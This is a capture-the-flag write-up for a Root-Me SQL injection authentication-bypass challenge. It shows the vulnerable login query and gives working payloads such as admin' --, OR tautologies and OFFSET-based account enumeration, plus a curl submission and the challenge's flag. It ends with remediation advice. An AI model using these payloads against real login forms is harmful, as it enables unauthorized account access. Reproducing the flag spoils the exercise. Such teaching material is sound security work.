---
title: "[Root-Me] Web - SQL injection - Authentication"
date: 2026-12-21 13:35:00 +0100
categories: [Web, Root-Me]
tags: [root-me, web, web-server, sqli, sql, authentication, sqlite, database]
image:
  path: /assets/post/root-me/icon.svg
  alt: Root-Me Logo
---

A write-up for the **SQL injection - Authentication** challenge from [Root-Me](https://www.root-me.org/en/Challenges/Web-Server/SQL-injection-Authentication) (Web - Server category).

## SQL injection - Authentication

**Goal**  
The challenge (`http://challenge01.root-me.org/web-serveur/ch9/`) presents a standard login form with `username` and `password` fields. The backend builds its SQL query by directly concatenating user input inside single-quoted string literals instead of using prepared statements. Our goal is to understand how the authentication query is constructed, log in as the **`admin`** user (not just the first user in the table), and obtain the validation flag.

**Tools used**
- Web browser (form input)
- `curl` *(alternative)*

**Solution**

1. **Understand the vulnerable query structure**

   When a login form concatenates raw input into SQL, the query typically looks like:

   ```sql
   SELECT username, password FROM users WHERE username = '$user' AND password = '$pass';
   ```

   If you submit a single quote (`'`) in the username field, the syntax breaks or behaves unexpectedly, confirming that quotes are not escaped or parameterized.

2. **Why a generic tautology logs in as `user1` instead of `admin`**

   If you enter `' OR '1'='1` in the form, the resulting query becomes:

   ```sql
   SELECT username, password FROM users WHERE username = '' OR '1'='1' AND password = '...';
   ```

   Because every row matches, the database returns the **first row in the table** (`user1`), which does not have administrator privileges and does not reveal the flag.

3. **Target the `admin` account directly using a SQL comment**

   To select the `admin` row specifically while skipping the password check, close the username string literal and comment out the rest of the `WHERE` clause with `--` (standard SQL / SQLite comment):

   - **Username:** `admin' --` (with a trailing space if required by the SQL dialect)
   - **Password:** *(anything, e.g. `test`)*

   The backend executes:

   ```sql
   SELECT username, password FROM users WHERE username = 'admin' --' AND password = 'test';
   ```

   Everything after `--` is ignored by the SQL parser, so the database returns the `admin` record and logs us in as administrator, displaying the flag: **`t0_W34k!$`**!

## Alternative Solutions

- **Without SQL comments (balancing the trailing quote)**: If `--` were filtered, you can keep the query syntactically valid using `AND`/`OR` precedence and a matching quote:
  - **Username:** `admin' OR '1'='2` *(or `' OR username='admin` in the password/username field)*
  - For example, entering `admin` as username and `' OR '1'='1` as password makes:
    ```sql
    SELECT * FROM users WHERE username = 'admin' AND password = '' OR '1'='1';
    ```
    Note that because `AND` binds tighter than `OR`, putting `' OR username='admin' AND '1'='1` guarantees that only the `admin` row matches!
- **Using `LIMIT 1 OFFSET 1`**: Even with a generic `' OR 1=1 LIMIT 1 OFFSET 1 --` clause, you can iterate through rows (`OFFSET 0`, `OFFSET 1`, `OFFSET 2`...) to discover all accounts in the table (`user1`, `admin`, etc.).
- **CLI submission with `curl`**:
  ```text
  $ curl -s -X POST "http://challenge01.root-me.org/web-serveur/ch9/" \
    --data-urlencode "username=admin' -- " \
    --data-urlencode "password=test"
  ```

## Security Notes (Remediation)

- **Always use parameterized queries (prepared statements)** so SQL structure and user data are strictly separated:
  ```php
  $stmt = $pdo->prepare('SELECT id, password_hash FROM users WHERE username = ?');
  $stmt->execute([$username]);
  ```
- Never store plaintext passwords in the database: fetch the user's `password_hash` by username and verify it in application code using `password_verify()` (Argon2id / bcrypt).

## Flag

> `t0_W34k!$`
{: .prompt-tip }
